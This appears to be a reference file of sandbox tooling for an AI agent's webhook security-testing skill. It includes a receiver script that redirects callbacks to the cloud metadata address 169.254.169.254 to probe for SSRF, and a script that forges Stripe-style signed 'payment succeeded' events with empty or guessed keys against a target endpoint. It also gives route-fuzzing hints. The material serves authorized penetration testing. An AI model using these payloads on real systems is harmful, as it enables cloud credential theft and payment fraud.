# webhooks: sandbox tooling

Reference material for the `webhooks` skill, moved out of SKILL.md unchanged.

## Tooling in the sandbox

- `interactsh-client -v` for registering a callback URL and reading deliveries (logs only; no replies, so for status/body control use the fake server below).
- A controllable receiver for outbound tests, with public HTTPS through the tunnel:

```bash
cat > /workspace/pocs/hook.py <<'PY'
import sys
from http.server import BaseHTTPRequestHandler, HTTPServer
class H(BaseHTTPRequestHandler):
    def do_POST(self):
        n = int(self.headers.get('Content-Length') or 0); b = self.rfile.read(n).decode('utf-8','replace')
        open('/workspace/pocs/hook.log','a').write(f"{self.command} {self.path}\n{self.headers}\n{b}\n---\n")
        if self.path.startswith('/r302'):
            self.send_response(302); self.send_header('Location', 'http://169.254.169.254/latest/meta-data/'); self.end_headers(); return
        self.send_response(200); self.send_header('Content-Type','application/json'); self.end_headers(); self.wfile.write(b'{"ok":true}')
    do_GET = do_POST
HTTPServer(('0.0.0.0', int(sys.argv[1])), H).serve_forever()
PY
python3 /workspace/pocs/hook.py 8099 &
cloudflared tunnel --url http://localhost:8099 --no-autoupdate
```
Use the printed `https://*.trycloudflare.com/` as the webhook URL, `/r302` for a redirect test. Read `hook.log` for headers, signature scheme (find the algorithm and which bytes are signed), and replays.
- Forge signed webhooks yourself once you have a secret you own (your own Stripe-style test endpoint): Python

```python
import hmac, hashlib, time, json, requests
body = json.dumps({"type":"payment_intent.succeeded","data":{"object":{"id":"pi_x","metadata":{"order_id":"<YOUR ORDER>"}}}}, separators=(",",":")).encode()
t = str(int(time.time()))
sig = hmac.new(b"", t.encode()+b"."+body, hashlib.sha256).hexdigest()   # empty-key test; try b"secret", b"whsec_test"
r = requests.post("https://TARGET/stripe/webhook", data=body,
    headers={"Stripe-Signature": f"t={t},v1={sig}", "Content-Type":"application/json"})
print(r.status_code, r.text[:200])
```
GitHub style: `X-Hub-Signature-256: sha256=<hmac(secret, rawbody)>`; Slack: `v0=` + hmac(secret, `v0:{ts}:{body}`); Shopify: base64 of hmac-sha256 over the raw body.
- `curl -i -X POST ... --data-binary @body.json -H 'X-Hub-Signature-256: sha256=...'` and compare status/state with an invalid signature baseline.
- `ffuf` for hidden webhook routes (`-w` with `webhook`, `webhooks`, `hook`, `hooks`, `callback`, `notify`, `ipn`, `events`, `api/webhook`, provider names); look in JS bundles, `.well-known`, OpenAPI, docs, and robots for paths.
- `browser_exec` to walk the integration UI (register webhook, trigger test, read delivery log), and to check what roles can see.
